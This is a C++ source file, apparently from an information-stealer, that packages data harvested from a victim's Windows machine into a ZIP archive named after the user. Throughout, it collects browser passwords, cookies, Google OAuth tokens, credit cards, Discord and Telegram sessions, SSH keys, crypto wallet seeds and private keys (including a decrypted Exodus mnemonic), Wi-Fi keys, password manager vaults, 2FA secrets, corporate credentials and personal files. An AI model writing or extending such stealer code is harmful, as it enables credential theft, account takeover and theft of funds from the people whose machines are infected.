#include "package.h"
#include "report.h"
#include "sysinfo.h"
#include "geo.h"
#include <cstdint>
#include <map>

std::string SafeName(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.' || c == ' ') {
            o += (char)c;
        } else if (!o.empty() && o.back() != '_') {
            o += '_';
        }
    }
    while (!o.empty() && (o.front() == ' ' || o.front() == '.')) o.erase(o.begin());
    while (!o.empty() && (o.back() == ' ' || o.back() == '.')) o.pop_back();
    if (o.empty()) o = "user";
    if (o.size() > 64) o.resize(64);
    return o;
}

static std::string SafeHost(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.') {
            o += (char)c;
        } else if (!o.empty() && o.back() != '_') {
            o += '_';
        }
    }
    if (o.empty()) o = "unknown";
    if (o.size() > 96) o.resize(96);
    return o;
}

// ---- ZIP writer minimo (stored, sin compresion) ----
namespace {
uint32_t CrcTable[256];
bool CrcReady = false;

void CrcInit() {
    if (CrcReady) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        CrcTable[i] = c;
    }
    CrcReady = true;
}

uint32_t Crc32(const uint8_t* p, size_t n) {
    CrcInit();
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++) c = CrcTable[(c ^ p[i]) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}

struct ZipEntry {
    std::string name;
    uint32_t crc = 0;
    uint32_t size = 0;
    uint32_t localOff = 0;
};

struct ZipWriter {
    std::vector<uint8_t> out;
    std::vector<ZipEntry> entries;

    static void Put16(std::vector<uint8_t>& v, uint16_t x) {
        v.push_back((uint8_t)(x & 0xFF));
        v.push_back((uint8_t)((x >> 8) & 0xFF));
    }
    static void Put32(std::vector<uint8_t>& v, uint32_t x) {
        v.push_back((uint8_t)(x & 0xFF));
        v.push_back((uint8_t)((x >> 8) & 0xFF));
        v.push_back((uint8_t)((x >> 16) & 0xFF));
        v.push_back((uint8_t)((x >> 24) & 0xFF));
    }
    static bool NonAscii(const std::string& s) {
        for (unsigned char c : s) {
            if (c >= 0x80) return true;
        }
        return false;
    }

    void Add(const std::string& name, const uint8_t* data, size_t n) {
        ZipEntry e;
        e.name = name;
        e.size = (uint32_t)n;
        e.crc = n ? Crc32(data, n) : 0;
        e.localOff = (uint32_t)out.size();
        uint16_t flags = NonAscii(name) ? 0x0800 : 0x0000;
        // local file header
        Put32(out, 0x04034B50u);
        Put16(out, 20);
        Put16(out, flags);
        Put16(out, 0);  // stored
        Put16(out, 0);  // mod time
        Put16(out, 0x21);  // mod date (1980-01-01+)
        Put32(out, e.crc);
        Put32(out, e.size);
        Put32(out, e.size);
        Put16(out, (uint16_t)name.size());
        Put16(out, 0);
        out.insert(out.end(), name.begin(), name.end());
        if (n) out.insert(out.end(), data, data + n);
        entries.push_back(e);
    }

    void Add(const std::string& name, const std::string& s) {
        Add(name, (const uint8_t*)s.data(), s.size());
    }

    std::vector<uint8_t> Finish() {
        uint32_t centralOff = (uint32_t)out.size();
        for (auto& e : entries) {
            uint16_t flags = NonAscii(e.name) ? 0x0800 : 0x0000;
            Put32(out, 0x02014B50u);
            Put16(out, 20);
            Put16(out, 20);
            Put16(out, flags);
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0x21);
            Put32(out, e.crc);
            Put32(out, e.size);
            Put32(out, e.size);
            Put16(out, (uint16_t)e.name.size());
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0);
            Put32(out, 0);
            Put32(out, e.localOff);
            out.insert(out.end(), e.name.begin(), e.name.end());
        }
        uint32_t centralSize = (uint32_t)out.size() - centralOff;
        Put32(out, 0x06054B50u);
        Put16(out, 0);
        Put16(out, 0);
        Put16(out, (uint16_t)entries.size());
        Put16(out, (uint16_t)entries.size());
        Put32(out, centralSize);
        Put32(out, centralOff);
        Put16(out, 0);
        return out;
    }
};
}  // namespace

// Parte Cookies.txt en archivos por host dentro de Cookies/<host>.txt.
// La linea Netscape: [httpprefix]host \t ... ; el host es el 1er campo.
static void SplitCookies(const std::string& lines, std::map<std::string, std::string>& perHost) {
    perHost.clear();
    size_t i = 0;
    while (i < lines.size()) {
        size_t j = lines.find('\n', i);
        std::string ln = (j == std::string::npos) ? lines.substr(i) : lines.substr(i, j - i);
        i = (j == std::string::npos) ? lines.size() : j + 1;
        if (ln.empty() || ln[0] == '#') continue;
        std::string body = ln;
        const char* kH = "#HttpOnly_";
        if (body.rfind(kH, 0) == 0) body = body.substr(10);
        size_t t = body.find('\t');
        std::string host = (t == std::string::npos) ? body : body.substr(0, t);
        if (host.empty()) host = "unknown";
        perHost[host] += ln + "\n";
    }
}

Package BuildPackage(const SysData& sys, const std::string& spark,
                     const std::string& clip, const std::vector<Shot>& shots,
                     const std::vector<DiscordHit>& hits, const BrowserOut& brow,
                     const TgOut& tg, const SshOut& ssh, const CryptoOut& crypto,
                     const ExodusOut& exo, const GamingOut& gm,
                     const WifiOut& wifi, const VpnOut& vpn,
                     const MailOut& mail, const PassmanOut& pm,
                     const TotpOut& totp, const CorpOut& corp, const FileGrabOut& fg) {
    Package p;
    std::string user = SafeName(sys.user.empty() ? sys.host : sys.user);
    p.zipName = "[" + user + "].zip";

    ZipWriter z;
    const std::string hdrCk = "# Netscape HTTP Cookie File\n";

    for (auto& b : brow.items) {
        std::string safe = SafeName(b.name);
        std::string dir = "Browsers/" + safe + "/";
        std::string ck = hdrCk;
        if (b.nskip > 0)
            ck += "# Skipped " + std::to_string(b.nskip) + " binary values\n";
        ck += b.cookies;
        z.Add(dir + "Cookies.txt", ck);
        z.Add(dir + "Passwords.txt", b.passwords);
        z.Add(dir + "GoogleOAuth.txt", b.google_oauth.empty() ? "No Google OAuth tokens found.\n" : b.google_oauth);
        z.Add(dir + "GoogleAccounts.txt", b.google_accounts.empty() ? "No Google site accounts found.\n" : b.google_accounts);
        {
            std::string gck = "# " + (b.google_ckflags.empty() ? "SID=0 HSID=0 SSID=0 SAPISID=0 APISID=0" : b.google_ckflags) + "\n";
            gck += hdrCk;
            gck += b.google_cookies;
            z.Add(dir + "GoogleCookies.txt", gck);
        }
        z.Add(dir + "CCs.txt", b.cards);
        z.Add(dir + "Autofills.txt", b.autofill);
        z.Add(dir + "History.txt", b.history);
        z.Add(dir + "Downloads.txt", b.downloads);
        z.Add(dir + "Bookmarks.txt", b.bookmarks);
        // Carpeta Cookies: un txt por host + todas juntas en Cookies.txt
        std::map<std::string, std::string> perHost;
        SplitCookies(b.cookies, perHost);
        for (auto& kv : perHost) {
            z.Add(dir + "Cookies/" + SafeHost(kv.first) + ".txt", hdrCk + kv.second);
        }
        for (auto& w : b.wallets) {
            std::string wn = w.name;
            for (auto& c : wn) {
                if (c == '\\' || c == '/') c = '_';
            }
            z.Add(dir + "Wallets/" + wn, w.data);
        }
    }

    z.Add("Discord/Tokens.txt", BuildTokenMsg(hits));
    {
        std::string acc = "Path: " + (tg.tdataPath.empty() ? "Not found" : tg.tdataPath) + "\n";
        acc += "Files: " + std::to_string(tg.nfiles) + "\n";
        z.Add("Telegram/Session.txt", acc);
        for (auto& f : tg.files) {
            std::string zn = "Telegram/" + f.rel;
            for (auto& c : zn) {
                if (c == '\\') c = '/';
            }
            z.Add(zn, f.data.data(), f.data.size());
        }
    }
    z.Add("Clipboard.txt", clip.empty() ? "Empty clipboard." : clip);
    z.Add("Network.txt", spark);
    {
        std::string acc = "Keys: " + std::to_string(ssh.nkeys) + "\n";
        acc += "Hosts: " + std::to_string(ssh.nhosts) + "\n";
        acc += "Files: " + std::to_string(ssh.nfiles) + "\n";
        for (auto& h : ssh.hosts) acc += "Host: " + h + "\n";
        acc += "Note: WinSCP/MobaXterm passwords are stored encrypted; "
               "raw values kept for offline decrypt.\n";
        z.Add("SSH/Summary.txt", acc);
        for (auto& f : ssh.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) {
                if (ch == '\\') ch = '/';
            }
            z.Add(zn, f.data.data(), f.data.size());
        }
    }
    for (auto& s : shots) {
        std::string fn = "screen-" + SafeName(sys.host) + "-" + std::to_string(s.idx) + ".png";
        z.Add(fn, s.png.data(), s.png.size());
    }
    // ---- Crypto: *.ldb + Desktop + Seeds/Keys/ExtensionPasswords ----
    {
        std::string seeds, keys, extpw;
        for (auto& h : crypto.hits) {
            if (h.source == "seed-regex") seeds += "[" + h.wallet + "] " + h.preview + "\n";
            else if (h.source == "privkey" || h.source == "keystore") keys += "[" + h.wallet + "] " + h.preview + "\n";
            else if (h.source == "ext-password") extpw += "[" + h.wallet + "] " + h.preview + "\n";
        }
        for (auto& h : crypto.hits) {
            if (h.file.data.empty()) continue;
            std::string zn = h.file.path;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Crypto/", 0) != 0) zn = "Crypto/" + zn;
            z.Add(zn, h.file.data.data(), h.file.data.size());
        }
        z.Add("Crypto/Seeds.txt", seeds.empty() ? "No seeds found.\n" : seeds);
        z.Add("Crypto/Keys.txt", keys.empty() ? "No keys found.\n" : keys);
        z.Add("Crypto/ExtensionPasswords.txt", extpw.empty() ? "No extension passwords found.\n" : extpw);
        std::string cs = "wallets=" + std::to_string(crypto.nwallets) +
                         " seeds=" + std::to_string(crypto.nseeds) +
                         " keys=" + std::to_string(crypto.nkeys) +
                         " files=" + std::to_string(crypto.nfiles) + "\n";
        z.Add("Crypto/Summary.txt", cs);
    }
    // ---- Gaming ----
    {
        for (auto& f : gm.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Gaming/", 0) != 0) zn = "Gaming/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Gaming/Roblox.txt", gm.roblox.empty() ? "No Roblox session found.\n" : gm.roblox);
        z.Add("Gaming/Sessions.txt", gm.sessions.empty() ? "No gaming sessions found.\n" : gm.sessions);
        std::string gs = "steam=" + std::to_string(gm.nsteam) +
                         " epic=" + std::to_string(gm.nepic) +
                         " riot=" + std::to_string(gm.nriot) +
                         " mc=" + std::to_string(gm.nmc) +
                         " roblox=" + std::to_string(gm.nroblox) +
                         " other=" + std::to_string(gm.nother) +
                         " files=" + std::to_string(gm.nfiles) + "\n";
        z.Add("Gaming/Summary.txt", gs);
    }
    // ---- Exodus decrypt (solo si unlocked) ----
    if (exo.unlocked) {
        std::string seed = "mnemonic: " + exo.mnemonic + "\nmaster: 0x" + exo.masterHex +
                           "\npriv: 0x" + exo.privHex + "\nchain: 0x" + exo.chainHex + "\n";
        z.Add("Crypto/Desktop/Exodus/seed.txt", seed);
        z.Add("Crypto/Desktop/Exodus/report.txt",
              exo.report.empty() ? "No report.\n" : exo.report);
    }
    // ---- Wifi ----
    {
        std::string txt;
        for (auto& n : wifi.nets) {
            txt += "SSID: " + n.ssid + " | Auth: " + (n.auth.empty() ? "?" : n.auth) +
                   " | Cipher: " + (n.cipher.empty() ? "?" : n.cipher) +
                   " | Key: " + (n.password.empty() ? "(no key / needs admin)" : n.password) + "\n";
        }
        z.Add("Wifi/Networks.txt", txt.empty() ? "No wifi networks found.\n" : txt);
        for (auto& f : wifi.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Wifi/", 0) != 0) zn = "Wifi/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Wifi/Summary.txt", "nets=" + std::to_string(wifi.nnets) +
                                  " files=" + std::to_string(wifi.nfiles) + "\n");
    }
    // ---- VPN ----
    {
        std::string txt;
        for (auto& p : vpn.profiles) txt += p + "\n";
        z.Add("VPN/Profiles.txt", txt.empty() ? (vpn.nfiles ? "(configs saved, no remote lines)\n" : "No vpn configs found.\n") : txt);
        for (auto& f : vpn.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("VPN/", 0) != 0) zn = "VPN/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("VPN/Summary.txt", "files=" + std::to_string(vpn.nfiles) + "\n");
    }
    // ---- Mail ----
    {
        std::string txt;
        for (auto& a : mail.accounts) txt += a + "\n";
        z.Add("Mail/Accounts.txt", txt.empty() ? "No mail accounts found.\n" : txt);
        for (auto& f : mail.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Mail/", 0) != 0) zn = "Mail/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Mail/Summary.txt", "accounts=" + std::to_string(mail.naccounts) +
                                  " files=" + std::to_string(mail.nfiles) + "\n");
    }
    // ---- Password managers ----
    {
        std::string txt;
        for (auto& v : pm.vaults) txt += v + "\n";
        z.Add("Vaults/Vaults.txt", txt.empty() ? "No vaults found.\n" : txt);
        for (auto& f : pm.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Vaults/", 0) != 0) zn = "Vaults/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Vaults/Summary.txt", "vaults=" + std::to_string((long)pm.vaults.size()) +
                                    " files=" + std::to_string(pm.nfiles) + "\n");
    }
    // ---- TOTP/2FA ----
    {
        std::string secrets;
        for (auto& h : totp.hits) {
            if (h.source == "otp-uri" || h.source == "shared_secret")
                secrets += "[" + h.app + "] " + h.preview + "\n";
        }
        for (auto& h : totp.hits) {
            if (h.file.data.empty()) continue;
            std::string zn = h.file.path;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("TOTP/", 0) != 0) zn = "TOTP/" + zn;
            z.Add(zn, h.file.data.data(), h.file.data.size());
        }
        z.Add("TOTP/Secrets.txt", secrets.empty() ? "No 2FA secrets found.\n" : secrets);
        z.Add("TOTP/Summary.txt", "apps=" + std::to_string(totp.napps) +
                                  " secrets=" + std::to_string(totp.nsecrets) +
                                  " files=" + std::to_string(totp.nfiles) + "\n");
    }
    // ---- Corp: CredMan + RDP + Cloud + DevOps + VPN corp + Remote ----
    {
        std::string acc;
        for (auto& a : corp.accounts) acc += a + "\n";
        z.Add("Corp/Accounts.txt", acc.empty() ? "No corporate accounts found.\n" : acc);
        for (auto& f : corp.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Corp/", 0) != 0) zn = "Corp/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Corp/Summary.txt", "credman=" + std::to_string(corp.ncreds) +
                                  " accounts=" + std::to_string(corp.naccounts) +
                                  " files=" + std::to_string(corp.nfiles) + "\n");
    }
    // ---- Files: Desktop/Documents/Downloads/USB ----
    {
        std::string names;
        for (auto& nm : fg.names) names += nm + "\n";
        for (auto& f : fg.files) {
            std::string zn = f.rel;
            for (auto& ch : zn) if (ch == '\\') ch = '/';
            if (zn.rfind("Files/", 0) != 0) zn = "Files/" + zn;
            z.Add(zn, f.data.data(), f.data.size());
        }
        z.Add("Files/List.txt", names.empty() ? "No interesting files found.\n" : names);
        z.Add("Files/Summary.txt", "files=" + std::to_string(fg.nfiles) +
                                   " bytes=" + std::to_string(fg.nbytes) + "\n");
    }

    p.data = z.Finish();
    return p;
}
